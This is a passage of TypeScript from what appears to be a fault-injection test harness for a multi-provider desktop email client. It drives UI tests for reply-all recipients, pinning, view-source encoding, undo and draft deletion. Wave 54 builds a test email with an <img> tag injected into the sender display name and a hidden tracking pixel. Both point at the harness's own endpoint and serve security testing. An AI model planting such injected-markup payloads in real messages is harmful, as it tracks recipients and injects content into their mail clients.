 * `src/utils/emailUtils.ts` (`splitAddressList` / `buildReplyAllRecipients`),
 * and `src/components/email/ThreadView.tsx` (`handleReplyAll`):
 *   - Deliver a standard RFC 5322 email whose `From`, `Reply-To`, `To`, and `Cc` headers
 *     contain corporate `"Last, First"` quoted display names (e.g. `"Doe, Jane" <jane@wave50.test>`,
 *     `"Smith, Bob" <bob@wave50.test>`, `"Ops, Carol" <carol@wave50.test>`,
 *     `Reply-To: "Reply, Alice" <reply-alice@wave50.test>`).
 *   - Sync so SuiteMail ingests the messages across all 5 providers (Gmail, IMAP, Proton, EWS, Graph).
 *   - Open each thread in the live UI, click ActionBar "Reply All", inspect the rendered recipient
 *     chips in the Composer modal (`button[data-recipient-remove]`), type a unique reply token, and
 *     click Send.
 *   - Oracle verifies:
 *       1. No bogus bare-name recipient chips lacking `@` (such as `"Reply"`, `"Doe"`, `"Smith"`, `"Ops"`)
 *          appear in the Composer UI.
 *       2. The outgoing RFC 2822 `To:` and `Cc:` headers transmitted to the server contain no bare
 *          non-email tokens, preserve all 4 expected recipients, and exclude the account's own email.
 */
async function runWave50UiReplyAllQuotedComma(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const primaryAccountIds = new Set(["gmail-1", "imap-1", "proton-1", "ews-1", "graph-1"]);
  const targets = manifest.mailboxes.filter((m) => primaryAccountIds.has(m.accountId));
  const tag = Date.now();

  interface ReplyAllPlan {
    mb: ChaosManifest["mailboxes"][number];
    subject: string;
    replyBodyToken: string;
    expectedEmails: string[];
    storedToAddresses: string | null;
    storedCcAddresses: string | null;
    storedReplyTo: string | null;
    composerChips: string[];
    bogusComposerChips: string[];
  }
  const plans: ReplyAllPlan[] = [];

  for (const mb of targets) {
    const subject = `Wave50ReplyAll-${mb.accountId}-${tag}`;
    const replyBodyToken = `Wave50ReplyAllToken-${mb.accountId}-${tag}`;
    const fromEmail = `alice-${mb.accountId}-${tag}@wave50.test`;
    const replyToEmail = `reply-alice-${mb.accountId}-${tag}@wave50.test`;
    const janeEmail = `jane-${mb.accountId}-${tag}@wave50.test`;
    const bobEmail = `bob-${mb.accountId}-${tag}@wave50.test`;
    const carolEmail = `carol-${mb.accountId}-${tag}@wave50.test`;

    const plan: ReplyAllPlan = {
      mb,
      subject,
      replyBodyToken,
      expectedEmails: [replyToEmail, janeEmail, bobEmail, carolEmail],
      storedToAddresses: null,
      storedCcAddresses: null,
      storedReplyTo: null,
      composerChips: [],
      bogusComposerChips: [],
    };
    plans.push(plan);

    await safeAttack("wave50-reply-all-quoted-comma", mb.accountId, `${mb.providerKind}-inject-quoted-comma`, async () => {
      const raw = buildMimeMessage({
        from: `"Sender, Alice" <${fromEmail}>`,
        to: [`"Doe, Jane" <${janeEmail}>`, mb.email],
        cc: [`"Smith, Bob" <${bobEmail}>`, `"Ops, Carol" <${carolEmail}>`],
        replyTo: [`"Reply, Alice" <${replyToEmail}>`],
        subject,
        date: new Date(Date.now() - 15_000),
        messageId: `<wave50-${mb.accountId}-${tag}@wave50.test>`,
        textBody: `Wave 50 Reply-All test with quoted comma display names for ${mb.accountId}.`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      return `subject=${subject}`;
    });
  }

  // Sync so SuiteMail ingests all 5 messages into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Drive live UI Reply-All + Send on all 5 providers
  for (const plan of plans) {
    await safeAttack("wave50-reply-all-quoted-comma", plan.mb.accountId, `${plan.mb.providerKind}-ui-reply-all-send`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        error?: string;
        threadId?: string;
        storedToAddresses: string | null;
        storedCcAddresses: string | null;
        storedReplyTo: string | null;
        composerChips: string[];
        bogusComposerChips: string[];
      }>(ep.adminUrl, "/fault/ui-reply-all-quoted-comma", {
        accountId: plan.mb.accountId,
        email: plan.mb.email,
        subject: plan.subject,
        replyBodyToken: plan.replyBodyToken,
      });
      if (!res.ok) throw new Error(`UI Reply-All driver failed: ${res.error ?? "unknown"}`);
      plan.storedToAddresses = res.storedToAddresses;
      plan.storedCcAddresses = res.storedCcAddresses;
      plan.storedReplyTo = res.storedReplyTo;
      plan.composerChips = res.composerChips;
      plan.bogusComposerChips = res.bogusComposerChips;
      return `chips=${res.composerChips.length}, bogus=${JSON.stringify(res.bogusComposerChips)}`;
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-reply-all", {
      accountId: plan.mb.accountId,
      subject: plan.subject,
      replyBodyToken: plan.replyBodyToken,
      selfEmail: plan.mb.email,
      expectedEmails: plan.expectedEmails,
      storedToAddresses: plan.storedToAddresses,
      storedCcAddresses: plan.storedCcAddresses,
      storedReplyTo: plan.storedReplyTo,
      composerChips: plan.composerChips,
      bogusComposerChips: plan.bogusComposerChips,
    });
  }

  // Restore default active account (gmail-1)
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Settle sync so Sent items reconcile
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));
}

/**
 * Wave 51: Live UI Pin Thread Persistence & IMAP/Proton Late-Root Reparenting Thread-State Preservation.
 *
 * Exercises live UI Pin (`ActionBar` Pin button) across all 5 providers plus Mute & Snooze on
 * IMAP/Proton, then triggers either routine reply sync (Gmail/EWS/Graph) or late-arriving
 * root+bridge reparenting (`src/services/imap/imapSync.ts:1637-1674`) on IMAP/Proton.
 *
 * When `reparentOps` moves messages from `oldTid` to `newTid` and deletes `oldTid`, it must
 * preserve local thread flags (`is_pinned`, `is_muted`, `is_snoozed`, `snooze_until`) instead of
 * inserting a blank default row into `threads` and wiping them out.
 */
async function runWave51UiPinAndReparentStatePersistence(manifest: ChaosManifest): Promise<void> {
  console.log("[chaos-attacker] === Wave 51: Live UI Pin Persistence & IMAP/Proton Late-Root Reparent State ===");
  const ep = manifest.endpoints;
  const primaryAccountIds = new Set(["gmail-1", "imap-1", "proton-1", "ews-1", "graph-1"]);
  const targets = manifest.mailboxes.filter((m) => primaryAccountIds.has(m.accountId));
  const now = Date.now();
  const tag = `W51_${now.toString(36)}`;

  interface ReparentTriplet {
    rootSubject: string;
    rootMsgId: string;
    bridgeSubject: string;
    bridgeMsgId: string;
    leafSubject: string;
    leafMsgId: string;
    initialThreadId?: string;
    immediateState?: number | null;
  }

  interface AccountPlan {
    mb: MailboxSpec;
    isImapLike: boolean;
    pin: ReparentTriplet;
    mute?: ReparentTriplet;
    snooze?: ReparentTriplet;
  }

  const makeTriplet = (accountId: string, kind: "pin" | "mute" | "snooze"): ReparentTriplet => {
    const rootSubject = `Wave51-${kind}-${accountId}-${tag}`;
    return {
      rootSubject,
      rootMsgId: `<w51-${kind}-root-${accountId}-${tag}@wave51.test>`,
      bridgeSubject: `Re: ${rootSubject} [bridge]`,
      bridgeMsgId: `<w51-${kind}-bridge-${accountId}-${tag}@wave51.test>`,
      leafSubject: `Re: ${rootSubject} [leaf]`,
      leafMsgId: `<w51-${kind}-leaf-${accountId}-${tag}@wave51.test>`,
    };
  };

  const plans: AccountPlan[] = targets.map((mb) => {
    const isImapLike = mb.providerKind === "imap" || mb.providerKind === "proton";
    return {
      mb,
      isImapLike,
      pin: makeTriplet(mb.accountId, "pin"),
      mute: isImapLike ? makeTriplet(mb.accountId, "mute") : undefined,
      snooze: isImapLike ? makeTriplet(mb.accountId, "snooze") : undefined,
    };
  });

  // Phase 1: Deliver initial messages into INBOX
  for (const plan of plans) {
    const { mb, isImapLike } = plan;
    await safeAttack("wave51-pin-reparent", mb.accountId, `${mb.providerKind}-phase1-deliver-initial`, async () => {
      const pinRaw = isImapLike
        ? buildMimeMessage({
            from: `Wave51 Pin <w51-pin@wave51.test>`,
            to: [mb.email],
            subject: plan.pin.leafSubject,
            date: new Date(now - 30_000),
            messageId: plan.pin.leafMsgId,
            inReplyTo: plan.pin.bridgeMsgId,
            references: [plan.pin.bridgeMsgId],
            textBody: `Wave 51 leaf reply for Pin reparenting test on ${mb.accountId}.`,
          })
        : buildMimeMessage({
            from: `Wave51 Pin <w51-pin@wave51.test>`,
            to: [mb.email],
            subject: plan.pin.leafSubject,
            date: new Date(now - 30_000),
            messageId: plan.pin.leafMsgId,
            textBody: `Wave 51 message for Pin persistence test on ${mb.accountId}.`,
          });

      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: pinRaw.toString("base64"),
      });

      if (plan.mute) {
        const muteRaw = buildMimeMessage({
          from: `Wave51 Mute <w51-mute@wave51.test>`,
          to: [mb.email],
          subject: plan.mute.leafSubject,
          date: new Date(now - 25_000),
          messageId: plan.mute.leafMsgId,
          inReplyTo: plan.mute.bridgeMsgId,
          references: [plan.mute.bridgeMsgId],
          textBody: `Wave 51 leaf reply for Mute reparenting test on ${mb.accountId}.`,
        });
        await adminFault(ep.adminUrl, "/fault/inject-raw", {
          providerKind: mb.providerKind,
          email: mb.email,
          mailbox: "INBOX",
          rawBase64: muteRaw.toString("base64"),
        });
      }

      if (plan.snooze) {
        const snoozeRaw = buildMimeMessage({
          from: `Wave51 Snooze <w51-snooze@wave51.test>`,
          to: [mb.email],
          subject: plan.snooze.leafSubject,
          date: new Date(now - 20_000),
          messageId: plan.snooze.leafMsgId,
          inReplyTo: plan.snooze.bridgeMsgId,
          references: [plan.snooze.bridgeMsgId],
          textBody: `Wave 51 leaf reply for Snooze reparenting test on ${mb.accountId}.`,
        });
        await adminFault(ep.adminUrl, "/fault/inject-raw", {
          providerKind: mb.providerKind,
          email: mb.email,
          mailbox: "INBOX",
          rawBase64: snoozeRaw.toString("base64"),
        });
      }

      return `delivered=${isImapLike ? 3 : 1}`;
    });
  }

  // Sync so SuiteMail ingests all initial messages into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Phase 2: Drive live UI Pin (all 5 providers) + Mute & Snooze (IMAP/Proton)
  for (const plan of plans) {
    const { mb, isImapLike } = plan;

    await safeAttack("wave51-pin-reparent", mb.accountId, `${mb.providerKind}-phase2-ui-pin`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        error?: string;
        threadId?: string;
        immediateIsPinned?: number | null;
      }>(ep.adminUrl, "/fault/ui-pin-thread", {
        accountId: mb.accountId,
        email: mb.email,
        subject: plan.pin.leafSubject,
      });
      if (!res.ok || !res.threadId) throw new Error(`UI Pin failed: ${res.error ?? "unknown"}`);
      plan.pin.initialThreadId = res.threadId;
      plan.pin.immediateState = res.immediateIsPinned ?? null;
      await adminFault(ep.adminUrl, "/fault/record-ui-pin-reparent", {
        accountId: mb.accountId,
        mode: "pin",
        leafSubject: plan.pin.leafSubject,
        initialThreadId: res.threadId,
        expectReparent: isImapLike,
        immediateState: res.immediateIsPinned ?? null,
      });
      return `threadId=${res.threadId} immediateIsPinned=${res.immediateIsPinned}`;
    });

    if (plan.mute) {
      await safeAttack("wave51-pin-reparent", mb.accountId, `${mb.providerKind}-phase2-ui-mute`, async () => {
        const res = await adminFaultJson<{
          ok: boolean;
          error?: string;
          threadId?: string;
          immediateIsMuted?: number | null;
        }>(ep.adminUrl, "/fault/ui-mute-thread", {
          accountId: mb.accountId,
          email: mb.email,
          subject: plan.mute!.leafSubject,
        });
        if (!res.ok || !res.threadId) throw new Error(`UI Mute failed: ${res.error ?? "unknown"}`);
        plan.mute!.initialThreadId = res.threadId;
        plan.mute!.immediateState = res.immediateIsMuted ?? null;
        await adminFault(ep.adminUrl, "/fault/record-ui-pin-reparent", {
          accountId: mb.accountId,
          mode: "mute",
          leafSubject: plan.mute!.leafSubject,
          initialThreadId: res.threadId,
          expectReparent: true,
          immediateState: res.immediateIsMuted ?? null,
        });
        return `threadId=${res.threadId} immediateIsMuted=${res.immediateIsMuted}`;
      });
    }

    if (plan.snooze) {
      await safeAttack("wave51-pin-reparent", mb.accountId, `${mb.providerKind}-phase2-ui-snooze`, async () => {
        const res = await adminFaultJson<{
          ok: boolean;
          error?: string;
          threadId?: string;
        }>(ep.adminUrl, "/fault/ui-snooze-thread", {
          accountId: mb.accountId,
          email: mb.email,
          subject: plan.snooze!.leafSubject,
        });
        if (!res.ok || !res.threadId) throw new Error(`UI Snooze failed: ${res.error ?? "unknown"}`);
        plan.snooze!.initialThreadId = res.threadId;
        plan.snooze!.immediateState = 1;
        await adminFault(ep.adminUrl, "/fault/record-ui-pin-reparent", {
          accountId: mb.accountId,
          mode: "snooze",
          leafSubject: plan.snooze!.leafSubject,
          initialThreadId: res.threadId,
          expectReparent: true,
          immediateState: 1,
        });
        return `threadId=${res.threadId}`;
      });
    }
  }

  // Phase 3: Deliver follow-up sync mutations (routine reply on Gmail/EWS/Graph; late-arriving root+bridge on IMAP/Proton)
  for (const plan of plans) {
    const { mb, isImapLike } = plan;
    await safeAttack("wave51-pin-reparent", mb.accountId, `${mb.providerKind}-phase3-deliver-reparent-or-reply`, async () => {
      if (!isImapLike) {
        const replyRaw = buildMimeMessage({
          from: `Wave51 Followup <w51-followup@wave51.test>`,
          to: [mb.email],
          subject: `Re: ${plan.pin.leafSubject}`,
          date: new Date(now - 5_000),
          messageId: `<w51-pin-reply-${mb.accountId}-${tag}@wave51.test>`,
          inReplyTo: plan.pin.leafMsgId,
          references: [plan.pin.leafMsgId],
          textBody: `Routine follow-up reply to verify is_pinned persists across delta sync on ${mb.accountId}.`,
        });
        await adminFault(ep.adminUrl, "/fault/inject-raw", {
          providerKind: mb.providerKind,
          email: mb.email,
          mailbox: "INBOX",
          rawBase64: replyRaw.toString("base64"),
        });
        return "delivered routine reply";
      }

      const injectRootAndBridge = async (t: ReparentTriplet, toArchive: boolean) => {
        const rootRaw = buildMimeMessage({
          from: `Wave51 Root <w51-root@wave51.test>`,
          to: [mb.email],
          subject: t.rootSubject,
          date: new Date(now - 120_000),
          messageId: t.rootMsgId,
          textBody: `Late-arriving root message for ${t.rootSubject}.`,
        });
        const bridgeRaw = buildMimeMessage({
          from: `Wave51 Bridge <w51-bridge@wave51.test>`,
          to: [mb.email],
          subject: t.bridgeSubject,
          date: new Date(now - 90_000),
          messageId: t.bridgeMsgId,
          inReplyTo: t.rootMsgId,
          references: [t.rootMsgId],
          textBody: `Late-arriving bridge message linking leaf to root for ${t.rootSubject}.`,
        });
        const endpoint = toArchive ? "/fault/inject-archive-raw" : "/fault/inject-raw";
        await adminFault(ep.adminUrl, endpoint, {
          providerKind: mb.providerKind,
          email: mb.email,
          mailbox: toArchive ? "Archive" : "INBOX",
          rawBase64: rootRaw.toString("base64"),
        });
        await adminFault(ep.adminUrl, endpoint, {
          providerKind: mb.providerKind,
          email: mb.email,
          mailbox: toArchive ? "Archive" : "INBOX",
          rawBase64: bridgeRaw.toString("base64"),
        });
      };

      await injectRootAndBridge(plan.pin, false);
      if (plan.mute) await injectRootAndBridge(plan.mute, true);
      if (plan.snooze) await injectRootAndBridge(plan.snooze, true);
      return "delivered late root+bridge for pin, mute, snooze";
    });
  }

  // Restore default active account (gmail-1)
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Settle sync so all late-arriving roots reparent and reconcile
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3500));
}

/**
 * Wave 52: Live UI "View Source" (RawMessageModal) UTF-8 Raw MIME Fidelity Across All 5 Providers
 *
 * Targets:
 * - `src/components/ui/ContextMenuPortal.tsx` ("View Source" -> `suitemail-view-raw-message`)
 * - `src/components/email/RawMessageModal.tsx` (`provider.fetchRawMessage(messageId)`)
 * - `src/services/email/gmailProvider.ts:141-146` (`atob(base64)` decodes raw UTF-8 bytes as Latin-1 mojibake)
 * - `src/services/email/imapSmtpProvider.ts:341`, `msgraphProvider.ts:187`, `ewsProvider.ts:186`
 *
 * Delivers an 8bit UTF-8 RFC 5322 email containing multi-byte UTF-8 characters
 * (`Café — 日本語 — résumé — 🚀`) to all 5 primary providers, triggers sync, then drives
 * the live Electron UI to right-click the message card, click "View Source", and verify
 * that `RawMessageModal` loads without error and renders the exact `Message-ID` and
 * uncorrupted UTF-8 text (not Latin-1 mojibake like `CafÃ©`).
 */
async function runWave52UiViewSourceUtf8Fidelity(manifest: ChaosManifest): Promise<void> {
  console.log("[chaos-attacker] === Wave 52: Live UI View Source (RawMessageModal) UTF-8 Fidelity ===");
  const ep = manifest.endpoints;
  const primaryAccountIds = new Set(["gmail-1", "imap-1", "proton-1", "ews-1", "graph-1"]);
  const targets = manifest.mailboxes.filter((m) => primaryAccountIds.has(m.accountId));
  const now = Date.now();
  const tag = `W52_${now.toString(36)}`;
  const utf8Sentinel = "Café — 日本語 — résumé — 🚀";
  const mojibakeMarker = "CafÃ©";

  const plans = targets.map((mb) => ({
    mb,
    subject: `Wave52ViewSource-${mb.accountId}-${tag}`,
    messageIdHeader: `<wave52-raw-${mb.accountId}-${tag}@wave52.test>`,
  }));

  // Phase 1: Deliver UTF-8 8bit RFC 5322 messages to all 5 providers
  for (const plan of plans) {
    const { mb, subject, messageIdHeader } = plan;
    await safeAttack("wave52-ui-view-source", mb.accountId, `${mb.providerKind}-deliver-utf8`, async () => {
      const raw = buildMimeMessage({
        from: `Wave52 Sender <w52-sender@wave52.test>`,
        to: [mb.email],
        subject,
        date: new Date(now - 10_000),
        messageId: messageIdHeader,
        textBody: `Wave 52 UTF-8 raw MIME test for ${mb.accountId}.\nUTF8_SENTINEL: ${utf8Sentinel}\nEnd of message.`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      return `delivered=${subject}`;
    });
  }

  // Sync so SuiteMail ingests all 5 messages into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Phase 2: Drive live Electron UI -> right-click message -> "View Source" -> inspect RawMessageModal <pre>
  for (const plan of plans) {
    const { mb, subject, messageIdHeader } = plan;
    await safeAttack("wave52-ui-view-source", mb.accountId, `${mb.providerKind}-ui-view-source`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        error?: string;
        modalError?: string | null;
        rawText?: string | null;
      }>(ep.adminUrl, "/fault/ui-view-raw-source", {
        accountId: mb.accountId,
        email: mb.email,
        subject,
      });

      await adminFault(ep.adminUrl, "/fault/record-ui-view-source", {
        accountId: mb.accountId,
        subject,
        messageIdHeader,
        utf8Sentinel,
        mojibakeMarker,
        ok: res.ok,
        error: res.error ?? null,
        modalError: res.modalError ?? null,
        rawText: res.rawText ?? null,
      });

      const hasUtf8 = Boolean(res.rawText && res.rawText.includes(utf8Sentinel));
      const hasMojibake = Boolean(res.rawText && res.rawText.includes(mojibakeMarker));
      return `ok=${res.ok} rawLen=${res.rawText?.length ?? 0} hasUtf8=${hasUtf8} hasMojibake=${hasMojibake} modalError=${res.modalError ?? "none"}`;
    });
  }

  // Switch back to default account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 53: Live UI "Undo Archive" & "Undo Trash" Toast Recovery Across All 5 Providers
 *
 * Targets `archiveThread` (`src/services/emailActions.ts:620-650`) and `trashThread`
 * (`src/services/emailActions.ts:681-711`) Undo toast handlers:
 * - Delivers two fresh INBOX messages per provider (Gmail, IMAP, Proton, EWS, Graph).
 * - Opens each message in the live Electron UI, clicks ActionBar Archive (or Delete),
 *   waits for the ActionFeedbackToast ("Conversation archived" / "Moved to Trash") and
 *   for the initial server mutation to complete, then clicks the real "Undo" button.
 * - Triggers a full sync and verifies both server ground truth and SQLite DB that the
 *   message was restored to INBOX (and is NOT left stranded in Archive or Trash).
 */
async function runWave53UiUndoArchiveAndTrash(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  console.log("[chaos-attacker] === Wave 53: Live UI Undo Archive & Undo Trash Toast Recovery ===");

  const providerKinds: Array<MailboxSpec["providerKind"]> = ["gmail", "imap", "proton", "ews", "msgraph"];
  const targets = providerKinds
    .map((kind) => manifest.mailboxes.find((m) => m.providerKind === kind))
    .filter((m): m is MailboxSpec => Boolean(m));

  const tag = Date.now().toString(36);
  const now = Date.now();

  const plans = targets.map((mb) => ({
    mb,
    archiveSubject: `Wave53UndoArchive-${mb.accountId}-${tag}`,
    trashSubject: `Wave53UndoTrash-${mb.accountId}-${tag}`,
  }));

  // Phase 1: Deliver 2 fresh INBOX messages per provider
  for (const plan of plans) {
    const { mb, archiveSubject, trashSubject } = plan;
    await safeAttack("wave53-ui-undo", mb.accountId, `${mb.providerKind}-deliver-pair`, async () => {
      for (const [idx, subject] of [archiveSubject, trashSubject].entries()) {
        const raw = buildMimeMessage({
          from: `Wave53 Sender <w53-sender@wave53.test>`,
          to: [mb.email],
          subject,
          date: new Date(now - (2 - idx) * 10_000),
          messageId: `<wave53-${idx}-${mb.accountId}-${tag}@wave53.test>`,
          textBody: `Wave 53 Undo recovery test (${idx === 0 ? "archive" : "trash"}) for ${mb.accountId}.`,
        });
        await adminFault(ep.adminUrl, "/fault/inject-raw", {
          providerKind: mb.providerKind,
          email: mb.email,
          mailbox: "INBOX",
          rawBase64: raw.toString("base64"),
        });
      }
      return `delivered=${archiveSubject},${trashSubject}`;
    });
  }

  // Sync so SuiteMail ingests all 10 messages into SQLite INBOX
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Phase 2: Drive live Electron UI -> Archive + Undo, then Trash + Undo for each provider
  for (const plan of plans) {
    const { mb, archiveSubject, trashSubject } = plan;
    for (const step of [
      { action: "archive" as const, subject: archiveSubject },
      { action: "trash" as const, subject: trashSubject },
    ]) {
      await safeAttack("wave53-ui-undo", mb.accountId, `${mb.providerKind}-ui-undo-${step.action}`, async () => {
        const res = await adminFaultJson<{
          ok: boolean;
          error?: string;
          toastSeen: boolean;
          undoClicked: boolean;
        }>(ep.adminUrl, "/fault/ui-action-and-undo", {
          accountId: mb.accountId,
          email: mb.email,
          subject: step.subject,
          action: step.action,
        });

        await adminFault(ep.adminUrl, "/fault/record-ui-undo-action", {
          accountId: mb.accountId,
          action: step.action,
          subject: step.subject,
          ok: res.ok,
          error: res.error ?? null,
          toastSeen: res.toastSeen,
          undoClicked: res.undoClicked,
        });

        return `action=${step.action} ok=${res.ok} toastSeen=${res.toastSeen} undoClicked=${res.undoClicked}${res.error ? ` err=${res.error}` : ""}`;
      });
    }
  }

  // Sync so any server-side divergence reconciles back into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3000));

  // Switch back to default account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 54: Live UI Context-Menu Reply / Reply-All Remote Image Beacon Leak &
 * Sender Display-Name HTML Injection (`ContextMenuPortal.tsx`).
 *
 * `ContextMenuPortal.tsx:52-59` (`buildQuote`) concatenates raw, unsanitized
 * `msg.body_html` AND unescaped `msg.from_name` / `msg.from_address`, and
 * `handleReply` (lines 286-295) / `handleReplyAll` (lines 311-321) pass that
 * HTML directly into `openComposer({ bodyHtml: buildQuote(lastMessage) })`
 * instead of `quotedHtml`. `Composer.tsx` loads `bodyHtml` straight into
 * TipTap (`editor.commands.setContent(initialBody)`) with the `Image`
 * extension enabled, immediately rendering live `<img>` elements and firing
 * remote tracking pixel HTTP requests even while `block_remote_images` is on.
 */
async function runWave54UiContextMenuReplyBeaconAndFromInjection(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  console.log("[chaos-attacker] === Wave 54: Live UI Context-Menu Reply / Reply-All Remote Beacon & From-Name HTML Injection ===");

  const providerKinds: Array<MailboxSpec["providerKind"]> = ["gmail", "imap", "proton", "ews", "msgraph"];
  const targets = providerKinds
    .map((kind) => manifest.mailboxes.find((m) => m.providerKind === kind))
    .filter((m): m is MailboxSpec => Boolean(m));

  const tag = Date.now().toString(36);
  const now = Date.now();

  const plans = targets.map((mb, idx) => {
    const menuAction: "Reply" | "Reply All" = idx % 2 === 0 ? "Reply" : "Reply All";
    const subject = `Wave54CtxReply-${mb.accountId}-${tag}`;
    const bodyBeaconUrl = `${ep.adminUrl}/context-reply-beacon/wave54-body-${mb.accountId}-${tag}.png`;
    const fromBeaconUrl = `${ep.adminUrl}/context-reply-beacon/wave54-fromname-${mb.accountId}-${tag}.png`;
    return { mb, menuAction, subject, bodyBeaconUrl, fromBeaconUrl };
  });

  // Phase 1: Deliver 1 crafted email per provider containing both a body_html remote beacon
  // and an RFC 5322 quoted sender display-name with an injected <img> tag.
  for (const plan of plans) {
    const { mb, subject, bodyBeaconUrl, fromBeaconUrl } = plan;
    await safeAttack("wave54-ui-context-reply", mb.accountId, `${mb.providerKind}-deliver-beacon`, async () => {
      const raw = buildMimeMessage({
        from: `"<img src='${fromBeaconUrl}'> Wave54 Tracker" <w54-tracker@wave54.test>`,
        to: [mb.email, "coworker@wave54.test"],
        subject,
        date: new Date(now - 5_000),
        messageId: `<wave54-${mb.accountId}-${tag}@wave54.test>`,
        textBody: `Wave 54 context-menu reply security test for ${mb.accountId}.`,
        htmlBody: `<html><body><p>Wave 54 context-menu reply security test for ${mb.accountId}.</p><img src="${bodyBeaconUrl}" width="1" height="1" alt="" /></body></html>`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      return `subject=${subject}, action=${plan.menuAction}`;
    });
  }

  // Sync so SuiteMail ingests all 5 messages into SQLite INBOX
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Phase 2: Right-click each thread card in the live EmailList and click Reply / Reply All
  for (const plan of plans) {
    const { mb, subject, menuAction } = plan;
    await safeAttack("wave54-ui-context-reply", mb.accountId, `${mb.providerKind}-ui-context-${menuAction.toLowerCase().replace(/\s+/g, "-")}`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        error?: string;
        observation?: { editorOpened: boolean; editorImgSrcs: string[]; quoteImgSrcs: string[] };
      }>(ep.adminUrl, "/fault/ui-context-menu-reply", {
        accountId: mb.accountId,
        providerKind: mb.providerKind,
        email: mb.email,
        subject,
        menuAction,
      });
      return `action=${menuAction} ok=${res.ok} editorOpened=${res.observation?.editorOpened ?? false} editorImgs=${res.observation?.editorImgSrcs.length ?? 0}${res.error ? ` err=${res.error}` : ""}`;
    });
  }

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 55: Live UI Reply-Draft Deletion in Drafts View — Original INBOX Message Preservation.
 *
 * Seeds an existing received INBOX email PLUS a reply draft in the SAME thread/conversation
 * across all 5 providers (Gmail, IMAP, Proton, EWS, MS Graph), syncs, and then deletes the
 * reply draft from the Drafts view via the real UI context menu ("Delete").
 *
 * Targets a catastrophic data-loss bug in ContextMenuPortal.tsx / ActionBar.tsx /
 * useKeyboardShortcuts.ts / draftDeletion.ts:
 *  - On non-Gmail providers (IMAP, Proton, MS Graph, EWS), Drafts-view Delete calls
 *    `permanentDeleteThread(accountId, threadId, [])`, which permanently deletes EVERY
 *    message in the thread on the server — including the original received INBOX email!
 *  - On Gmail, `deleteDraftsForThread()` calls `deleteThreadFromDb(accountId, threadId)`,
 *    wiping the entire thread (including the received INBOX email) from local SQLite!
 */
async function runWave55UiReplyDraftDeletePreservesInbox(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  console.log("[chaos-attacker] === Wave 55: Live UI Reply-Draft Deletion in Drafts View — INBOX Preservation ===");

  const providerKinds: Array<MailboxSpec["providerKind"]> = ["gmail", "imap", "proton", "ews", "msgraph"];
  const targets = providerKinds
    .map((kind) => manifest.mailboxes.find((m) => m.providerKind === kind))
    .filter((m): m is MailboxSpec => Boolean(m));

  const tag = Date.now().toString(36);
  const now = Date.now();

  const plans = targets.map((mb) => {
    const originalSubject = `Wave55OrigInbox-${mb.accountId}-${tag}`;
    const draftSubject = `Re: ${originalSubject}`;
    const originalMessageId = `<wave55-orig-${mb.accountId}-${tag}@wave55.test>`;
    const draftMessageId = `<wave55-draft-${mb.accountId}-${tag}@wave55.test>`;
    return { mb, originalSubject, draftSubject, originalMessageId, draftMessageId };
  });

  // Phase 1: Seed 1 received INBOX email + 1 reply draft in the SAME thread on every provider
  for (const plan of plans) {
    const { mb, originalSubject, draftSubject, originalMessageId, draftMessageId } = plan;
    await safeAttack("wave55-reply-draft-preserve", mb.accountId, `${mb.providerKind}-seed-reply-draft-thread`, async () => {
      const origRaw = buildMimeMessage({
        from: `Important Sender <sender-${mb.accountId}@wave55.test>`,
